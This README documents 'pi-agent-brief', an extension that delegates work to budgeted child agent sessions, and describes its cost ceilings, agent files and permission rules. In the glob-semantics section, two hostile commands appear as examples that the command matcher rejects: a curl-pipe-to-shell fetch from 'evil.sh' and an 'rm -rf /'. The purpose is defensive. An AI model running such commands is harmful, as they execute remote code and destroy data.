# pi-agent-brief

Brief an isolated agent, get a bounded digest back — with an optional hard cost ceiling.

`pi-agent-brief` is a Pi extension that delegates work to isolated Pi sessions and returns
a bounded, costed result. It exposes **one tool, `brief`**, with three modes:

- `task` — one child session runs one task
- `tasks` — up to 8 independent tasks, four at a time by default
- `chain` — sequential steps; each sees the previous step's output

It competes on one axis only: **cost and predictability**. Every run reports exact token
and cost figures. A ceiling is opt-in: set `maxTokens`/`maxCostUsd` (or the session flags)
and the run cannot exceed it; omit them and the child runs until it finishes, bounded only
by the model's context window and your abort. A session that has a ceiling and has spent
it refuses to start new work.

---

## Quick start

```bash
npm install        # once
pi -ne -e ./index.ts   # loads the checkout in a throwaway session
```

`-ne` skips extension discovery, so an installed copy of this package cannot conflict with
the checkout. Once published: `pi install npm:pi-agent-brief`.

The extension registers the `brief` tool, the `/agents` command, the `/brief-usage`
command, the `/brief-progress` command, the `/brief-live` command and the `/brief-cancel`
command. Two flags control the session budget; a third sets how many children run at once:

| Flag | Meaning | Default |
|---|---|---|
| `--brief-max-tokens` | Per-session token ceiling | unlimited |
| `--brief-max-cost-usd` | Per-session USD ceiling, enforced only when the provider reports cost | none |
| `--brief-max-concurrent` | Concurrent children in `tasks[]`, clamped to the 8-step ceiling | `4` |

Example:

```bash
pi -ne -e ./index.ts --brief-max-tokens 200000 --brief-max-cost-usd 0.50
```

---

## Using the `brief` tool

Exactly one of `task`, `tasks` or `chain` is required:

```ts
brief({ task: "Read src/index.ts and summarise the wiring" })
brief({ agent: "scout", task: "Survey the dependency tree for unused packages" })
brief({
  tasks: [
    { agent: "scout", task: "List every test file under tests/", label: "inventory" },
    { agent: "reviewer", task: "Check each test file has a matching source module", label: "coverage" },
  ],
})
brief({
  chain: [
    { agent: "scout", task: "Find the three slowest functions in src/", label: "find" },
    { agent: "reviewer", task: "Propose optimisations for the functions above", label: "fix" },
  ],
})
```

- `agent` names an agent configuration (defaults to `worker`). The package ships three
  agents — `scout` (read-only exploration), `worker` (general-purpose default) and
  `reviewer` (read-only review, armed with the `review-checklist` skill). Your own agents
  live in `.pi/agents/<name>.md` in the project, or in the global agent directory, and
  shadow a same-named shipped agent. List them with `/agents`. A child inherits the
  parent session's model and thinking level when the agent does not set `model` or
  `thinking`; a shipped agent sets neither, so it runs on the model you are already
  using. The model sees the full agent list in a `brief_catalog` system-prompt section
  (name, description, tools, default skills), so it can pick an agent without calling
  `/agents` first. Skills are listed natively by Pi's `<skills>` section; the catalog adds
  the line that connects them to `brief({skills: [...]})`.
- `tasks` accepts up to 8 steps; `chain` accepts up to 8 steps. Four run concurrently by
  default (`--brief-max-concurrent`, clamped to 8) — except that steps whose agent can
  write (`write`, `edit`, `bash`, or no tool restriction at all) are serialized among
  themselves, so two children never write to one tree at once. Read-only steps keep full
  concurrency. A step may set `writes: false` to opt out when the caller knows the task
  only reads: the default agent (`worker`) has no tool restriction, so without it a
  `tasks[]` call with workers runs sequentially. The call line marks the serialized steps
  with `*`. `writes` is `tasks`-only: a `chain` step rejects it, because `chain` is
  sequential by definition.
- `skills` arms skills for the call: `skills: true` uses Pi's native loader (hints only),
  `skills: [name]` injects "read `<path>` before starting" for each named skill, and
  `skills: false` disables skills entirely. A per-call list unions with the agent's own
  list. A manual skill (one the author marked `disable-model-invocation: true`) is armed
  only when the user's message names it. A `tasks[]`/`chain[]` step may carry its own
  `skills: [name]` list; the effective set for the step is the union of agent, call-level
  and step-level skills. So three agents can each bring their own skill in a single
  `tasks[]` call instead of needing three separate calls or three agent files.
- `context` is a call-scoped block prepended to the child prompt: task scope, check
  command, known facts. It does not duplicate `AGENTS.md`, which Pi injects as repository
  context automatically.
- `maxTokens` and `maxCostUsd` set a per-child ceiling; they layer over the agent's
  `.md` values over the global constant (step > call > agent > global). A `tasks[]`/`chain[]`
  step may carry its own `maxTokens`/`maxCostUsd`, giving that child its own isolated
  ceiling (see "Per-child budget isolation"). The call-level value is **not a total for the
  call**: every step gets that much, and the session ceiling is the total. Omit both and
  the child is unlimited.
- `timeoutMs` is a wall-clock checkpoint. When it fires, the child is asked to wrap up and
  the session file survives so `resume` can point at it. There is **no default**: a run is
  bounded by its ceilings when set, by the model's context window, and by your abort, not
  by a clock, so a child that needs ten minutes gets ten minutes. Pass `timeoutMs` when you
  want a deadline.
- **Stopping a run.** Abort the parent turn (Esc) and the child is aborted and stopped with
  it; a `chain` starts no further step. With no default time ceiling this is the stop, and
  it costs nothing to use: the child's session file is still reported, so `resume` works
  afterwards.
- `resume` takes a session path from a previous run and reopens it instead of starting
  fresh. With `tasks[]` and `chain[]`, pair it with `resumedStepIndex` (default `0`) to name
  which step the path belongs to: steps before it are skipped, the step at it reopens the
  session, and steps after it start fresh. `resumedStepIndex` without `resume` is a load
  error, and an index outside the step range is rejected. The session budget stays shared,
  so a resume cannot bypass the ceiling; the per-call budget is new.
- `background: true` runs the call in the background: `brief` returns a `jobId` immediately
  without waiting, and `brief-result` collects the digest when ready. Use it for long
  exploration or review work that should not block the parent turn. While the job runs,
  `brief-result` reports `status: "running"`; when finished it returns the full digest
  envelope. A failed job reports its error. `brief-result({ jobId, cancel: true })` stops a
  running job: its children are aborted, and the job is reported as `cancelled` instead of
  coming back as `completed` when the last child returns. A background job is deliberately
  not tied to the tool call's abort signal, because it outlives that call — `cancel` is how
  you stop it. Completed, failed and cancelled jobs are dropped from memory after
  collection, and at most 1000 jobs are held (the oldest is evicted). Each job
  also leaves a durable record, so after a restart `brief-result` still knows the job: one
  that was running is reported as `interrupted`, and one that had completed reports its
  metadata and `session` path (the digest itself is not retained — the child's session file
  holds the conversation).

### What a run returns

Every step returns an envelope line followed by the child's last assistant message, truncated
to a fixed bound (nothing is condensed — only cut):

```
[scout ok tokens=12400/150000 left=588000 cost=$0.0123 ctx=8% session=/sessions/child.jsonl]
<digest text>
[truncated: 340 lines, 51200 bytes total]
```

With no ceiling (the default), the envelope has no `/max` and `structuredContent.maxTokens`
is `null`:

```
[scout ok tokens=12400 left=588000 cost=$0.0123 ctx=8% session=/sessions/child.jsonl]
```

When the budget, not the agent, ended the run, the envelope also carries the overshoot and
why:

```
[reviewer aborted tokens=14610/4000 over=+10610 left=961190 cost=$0.0000 ctx=1% session=...]
[budget] tokens 14610 > maxTokens 4000; still over after the grace turn
```

Each finished step of a `tasks[]` or `chain[]` call also gets its own display block in the
transcript, so four children are four blocks rather than one concatenated message. The
block is a custom session entry: it renders live, survives `/resume`, and never enters the
LLM context, so it costs no tokens. It keeps a short preview of the digest; the full text
is in the tool result.

While the call runs, a widget above the editor shows the launch view: one row per child
from the moment it starts, so four children are four rows, not one line:

```
brief · session 14000 tokens
▸ survey (scout) · 12s
▸ review (reviewer) · 8s
✓ inventory (scout) · 3400 tokens
```

The widget is a UI surface, not a message: it costs no context tokens. The three surfaces
are deliberate: **widget = launch**, **`brief-step` entry = result**, **tool result =
what the model reads**.

Fields:

- `label` — the step's display identity
- `status` — `ok`, `timeout`, `aborted`, `denied`, `error`, or `refused`. `aborted` means
  the run was stopped before it finished — by the budget ceiling or by the caller's abort;
  the body says which when the child had no final message
- `tokens` / `maxTokens` — spend vs. ceiling for this call. `maxTokens` is the *effective*
  ceiling: when the session has less left than the per-call ceiling, it is clamped to what
  remains, so the number here is always the one that was enforced. With no ceiling, the
  envelope prints `tokens=N` and `structuredContent.maxTokens` is `null`
- `over` — present only when the grace turn pushed the run past `maxTokens`; the figure is
  how far past. The ceiling is soft by one turn (see "Budget model"), so this is the
  documented overshoot made visible, not a ceiling that was ignored
- `[budget] ...` — a second line naming why the budget ended the run, absent when the agent
  ended it
- `left` — session tokens left after this run, so the model can decide whether to start
  more work without a second call
- `cost` — `$0.0000`, or `cost=unavailable` when the provider reported no usable figure
- `ctx` — context fill in percent, or `ctx=?`
- `session` — the child's session file, or `session=none`

The tool also carries `outputSchema`, so codemode scripts can branch on `status` without
parsing the envelope. For `tasks[]` and `chain[]`, `structuredContent` carries every step
in `steps` and repeats the last step on top, so a script that reads only the top-level
fields keeps working. While the call runs, each completed step is reported through the
host's update channel, so the call line fills in as steps finish. Conversations are
retained in memory (last 20 runs) so a digest that looks wrong can be re-checked — there
is no `resume` viewer in v1.

### Session spend

When a session ceiling is set, it is checked against tokens *committed* — spent plus the
worst case of steps still running — not spent alone. A `tasks[]` call therefore cannot
breach the ceiling by starting four children before any of them reports usage: each step
reserves its per-call ceiling, clamped to what is left, and the clamp is what `maxTokens`
shows. With no session ceiling (the default), nothing is reserved and nothing is refused.

`/brief-usage` prints the session total, the headroom and a per-label breakdown read from
the durable run records, so it survives compaction and a restart:

```
brief usage — session 412000/1000000 tokens (588000 left), cost $0.0123
  label   runs   tokens      cost  last
  scout      2    24800   $0.0246  ok 2026-12-19 14:02
  worker     1     2300   $0.0000  ok 2026-12-19 14:05
  total      3    27100   $0.0246
```

Each finished child's usage is also recorded with `pi.appendUsage` (kind `subagent`), so
the host's own footer and `/session` totals count the children, not just the parent. The
record is metadata: it does not enter the LLM context.

`/brief-progress` shows what `brief` is doing right now: active background jobs with their
elapsed time, active `tasks[]` steps with their token spend and context fill, and the
session headroom:

```
brief progress — session 412000/1000000 tokens (588000 left)
  2 agent(s) running:
    survey (scout) — 12 s, 34 000 tokens, ctx=18%
    review (reviewer) — 8 s, 12 000 tokens, ctx=5%
  1 background job(s) running:
    brief-1234567890-abcdef (unnamed) — 45 s
```

`ctx=` shows the context fill reported by the child's `getSessionStats()` — it appears once
a step finishes. While a step is still running, elapsed time and token spend are shown
live; context fill is added when the child reports it.

### Live progress without calling a command

While `brief` runs, the host renders a live progress line every 2 seconds — no need to run
`/brief-progress` manually. It shows active agents, their elapsed time, token spend, and
the session headroom:

```
brief progress — 2 agent(s) running; survey (scout): 12s; review (reviewer): 8s; session 412000/1000000 tokens (588000 left)
```

This appears automatically in the parent session while `tasks[]` or `chain[]` executes.

### Compaction

The host auto-compacts when a child reaches the model's context window (default
`compaction.enabled: true`, `reserveTokens: 16384`, `keepRecentTokens: 20000`). The child
continues on a compacted context. The spend counter does **not** reset: `tokens` and the
session total keep accumulating, and a ceiling still counts the whole run. `ctx=` drops
after compaction because it is the context fill, not the spend. The summarisation call
itself is counted too: the host reports it on `compaction_end`, and `brief` adds it to the
same accumulators.

### Watching and steering a running child: `/brief-live`

Pi has no tab bar, so the live view is an overlay over the child process that is already
running. `/brief-live` lists the children the parent can still reach, with elapsed time,
token spend and status:

```
survey (scout) — 12s, 34000 tokens running
review (reviewer) — 8s, 12000 tokens running
```

Selecting one opens a menu:

- **watch the transcript** — a read-only overlay of the child's messages, refreshed on
  `message_end`, `tool_execution_end` and `turn_end`. `Esc` closes it, `r` refreshes.
- **steer** — a message the child sees after its current tool calls. Use it to redirect a
  child that is going the wrong way.
- **follow up** — a message the child sees after the current turn.
- **abort** — stop the child. Its tokens are already spent; the session file stays for
  `resume`.
- **send to the main session** — pull the child's last assistant text into the main
  session, either as an envelope plus a 1 000-character preview or as the full digest. The
  preview is the default because the full digest is the only thing here that costs
  main-session tokens (up to 50 KB, roughly 12-13 k tokens), and on a foreground call it
  duplicates the tool result. While the main session is streaming the message is queued as
  a follow-up; when it is idle (a background job) it starts a turn.

The overlay and the menu cost no main-session tokens: they read the child over RPC and
render in the TUI. Only "send to the main session" adds a message to the main context, and
you choose its size. The child cannot push into the main session — it is a separate
process — so the parent pulls.

A child is reachable while `brief` is awaiting it. Once the run returns, the digest is in
the tool result and the child is stopped; `/brief-live` then lists it as `done` until the
next session starts. The listing reads each running child's `getSessionStats()` before it
renders, so the token figure is current, not the value from the last finished step.

### Stopping a background job: `/brief-cancel`

A foreground run is stopped with Esc: the parent turn aborts, the signal reaches every
child, and a `chain` starts no further step. A background job deliberately outlives that
signal, so it has its own command:

```
/brief-cancel
```

It lists the running jobs and offers each one plus `cancel all`. Cancelling aborts the
job's controller, which aborts its children, and records the job as `cancelled` — a
cancelled job never comes back as `completed` when its last child returns. `/brief-live`
→ abort stops one child; `/brief-cancel` stops the job.

---

## Writing an agent

An agent is a Markdown file: YAML frontmatter plus a system prompt in the body. The file
name is the agent's name (a `name` field is accepted only when it matches). Unknown fields
are a load error, never ignored.

| Field | Meaning |
|---|---|
| `description` | Required. What the agent is for. |
| `tools` | Tool allowlist for the child. `none` or empty means no tools. |
| `disallowed_tools` | Tools removed from the inherited set. |
| `model` | Exact `provider/modelId`; fuzzy resolution is out. Omitted: inherits the parent session's model. |
| `thinking` | `off` / `minimal` / `low` / `medium` / `high` / `xhigh` / `max`. |
| `prompt_mode` | `replace` (default) or `append` the system prompt. |
| `extensions` | `true` (default) inherits MCP/extension tools; `false` or a list. |
| `skills` | `true` (hints), `[name]` (arm, injects a read line) or `false`. |
| `permissions` | Rule array, see "Permissions model". |
| `max_tokens` / `max_cost_usd` | Per-call ceilings, see "Budget model". |
| `temperature` / `seed` | Forced on the provider payload via `before_provider_request`. |
| `max_turns`, `inherit_context` | Not part of the load contract in v1 (Q45): an agent carrying either field is a load error, not a silent skip. |

---

## Shipped resources

The package ships three agents, one prompt template and one skill; the host discovers the
package's `prompts/` and `skills/` directories through `resources_discover`, so nothing has
to be copied into `.pi/` first.

- **Agents** — `scout` (read-only exploration), `worker` (general-purpose, no domain: the
  role goes in the task), `reviewer` (read-only review, armed with the
  `review-checklist` skill). Project and global agents shadow same-named shipped ones.
- **`/implement-and-review <task>`** — a prompt template that drives `brief`: a two-step
  chain (worker implements, reviewer reviews the output), at most two fix rounds, then a
  report of every envelope line and the open issues.
- **`review-checklist`** — the skill the reviewer follows: correctness, edge cases, error
  handling, tests, naming, consistency; one block per issue and a one-line verdict.

---

## Budget model

**There is no default ceiling.** A run is bounded by what you set, by the model's context
window, and by your abort (Esc). `maxTokens`/`maxCostUsd` are opt-in: omit them and the
child runs until it finishes. This is deliberate (Q84): a giant project review needs more
than any fixed default, and a ceiling that silently truncates the work is worse than no
ceiling at all.

Ceilings have three levels:

| Level | Source | Precedence |
|---|---|---|
| Global constant | `src/budget.ts` | lowest (unlimited) |
| Agent `.md` | `max_tokens`, `max_cost_usd` frontmatter | middle |
| Per call / per step | `maxTokens`, `maxCostUsd` tool parameters | highest |

Each field resolves independently: a call that sets only `maxTokens` still inherits the
agent's `maxCostUsd`. A step's own `maxTokens`/`maxCostUsd` wins over the call-level value
(Q78).

- **Tokens are enforced only when a ceiling is set.** USD is enforced only when a ceiling
  is set *and* the provider reports a usable cost figure. If the provider reports none, the
  report says `cost=unavailable` rather than silently skipping the ceiling — a USD ceiling
  enforced on an estimate is a weaker promise than one enforced on a billed figure, and the
  report says which.
- **The ceiling is inclusive:** `tokens > maxTokens` fires; `tokens === maxTokens` does not.
- **One ceiling, one grace turn.** The turn that crosses the ceiling returns `wrap-up`; the
  next turn that is still over returns `abort`. The overshoot is a documented guarantee
  boundary, not a bug. It is visible: the envelope prints `over=+N` and a `[budget]` line
  naming the ceiling that fired. A ceiling below one turn of context (roughly 10 000 tokens
  for a reviewer) will cross on the first tool-result turn and abort after the grace turn,
  so pick a ceiling that leaves room for at least two turns.
- **A session that is already over its ceiling refuses to start**, naming the figure and the
  flag (`brief-max-tokens` or `brief-max-cost-usd`). This only applies when a session
  ceiling is set; with the default there is nothing to exhaust. There is no override
  parameter — the model cannot raise its own ceiling.
- The session budget lives in a durable `appendEntry` record, not in message sums, so
  compaction cannot reset it.

### Per-child budget isolation (0.6.0)

A `tasks[]` or `chain[]` step may carry its own `maxTokens`/`maxCostUsd`, giving each
child its own isolated ceiling:

```ts
brief({
  tasks: [
    { agent: "scout", task: "Survey the tree", label: "survey", maxTokens: 50_000 },
    { agent: "reviewer", task: "Review the output", label: "review", maxTokens: 100_000 },
  ],
})
```

When a session ceiling is set, the session budget reserves only the child fixed cost
(2 500 tokens) per concurrent step instead of the full per-call ceiling, so 4 children can
start simultaneously with only 10 000 reserved. Each child is independently capped at its
own ceiling — a runaway child cannot drain the session budget or block siblings from
starting.

The call-level `maxTokens` is the default for *each* child, not a total that the steps
share. To give four children 4 000 each, pass `maxTokens: 4000` once; to give them
different ceilings, set `maxTokens` on each step. The session ceiling
(`--brief-max-tokens`, unlimited by default) is the total.

---

## Permissions model

Agent frontmatter may carry a `permissions` array. Each rule is `{ action, resource, effect }`:

```yaml
permissions:
  - { action: "*",    resource: "*",      effect: deny  }   # broad first
  - { action: "read", resource: "src/**", effect: allow }   # exception last
  - { action: "bash", resource: "git *",  effect: allow }
```

- **Last matching rule wins** — write "deny everything, allow exceptions" top-down.
- **No matching rule means allow.** The model is a filter layered on the parent's `--tools`
  list, not a whitelist. A whitelist is a leading catch-all deny.
- `effect: ask` is a load error — a headless child has no one to ask.
- An unknown field in a rule is a load error.
- Paths are canonicalized with `realpath` before matching, so a symlink cannot bypass a
  directory rule. A path that does not exist yet (the target of a `write`) resolves its
  deepest existing ancestor and appends the rest.
- Two enforcement levels: the parent filters `--tools` (coarse), the child checks
  `tool_call` for paths and commands (fine). Rules cross the boundary as a temp file plus
  `PI_AGENT_BRIEF_RULES`; a variable that is set but unreadable is a load error, never
  "no rules".

### Glob semantics

Defined in `src/permissions.ts`, not borrowed from a library:

| Pattern | Meaning |
|---|---|
| `*` | Any run of characters inside one path segment, including none. Matches a leading dot, so `*` covers `.env`. |
| `?` | Exactly one character inside one path segment. |
| `**` | Zero or more whole path segments. `src/**` matches `src`, `src/a` and `src/a/b`. |
| `[`, `]`, `{`, `}` | Literal. No brace expansion, no character class. |

- A pattern with no `/` matches the base name at any depth — that is what makes
  `resource: "*"` a catch-all.
- A pattern with a `/` is anchored at `cwd` unless it is absolute. Patterns are written
  with `/` on every platform.
- Command patterns match the whole command line, anchored at both ends, and are
  **quote-aware**: `git *` matches `git push` and `git commit -m "fix; typo"`, but not
  `git push; curl evil.sh | sh`, `git push && rm -rf /` or `sudo git push`. Shell
  separators (`;`, `&`, `|`, `$`, `(`, `)`, backtick, newline) only count outside
  quotes — a `;` inside a quoted argument is part of the argument, a `;` after it ends
  the match.

---

## Checkout plus an installed copy

If the package is installed under `~/.pi/agent/npm` and you run the checkout with
`pi -ne -e ./index.ts`, a child spawned by `brief` used to fail with `Tool "brief"
conflicts with <checkout>`: the parent's `-ne` does not reach the child, and the shipped
agents have `extensions: true`, so the child discovered the installed copy. Fixed in Q88:
`isCheckoutEntry` detects a checkout (not under the agent dir or `cwd/.pi/extensions`) and
the child is started with `-ne` plus the explicit `--extension`. Installed and
project-install cases keep `extensions: true` and are discovered at the same path, so the
host's path-based conflict check does not fire.

## What's not in v1

A full interactive widget/fleet view (the small launch widget is in, Q87), `steer` as a
`brief` *tool parameter* (the human-driven `/brief-live` steer is in), workflow engine,
fan-out over a list, iterate-until criterion, worktree management, nested delegation,
model fallback chains, benchmark-informed model selection, and a `resume` viewer.
Automated integration via `pi-coding-agent-test` is rejected (Q89): it pulls `playwright`
and `node-pty` for one or two scenarios. The real-spawn gap is covered by the smoke test
and the e2e matrix; the TUI overlay and widget stay manually verified.
`temperature`/`seed` are forced on the
request, but whether a given provider honours them is outside this extension's control.

`.dev/`, `AGENTS.md` and the decision log are local-only and gitignored; the public tree
ships code, the shipped resources (`agents/`, `prompts/`, `skills/`), `README.md`,
`CHANGELOG.md`, `SECURITY.md`, `CONTRIBUTING.md` and `LICENSE` only.

---

*Last updated: 2026-12-20, version 0.7.0.*
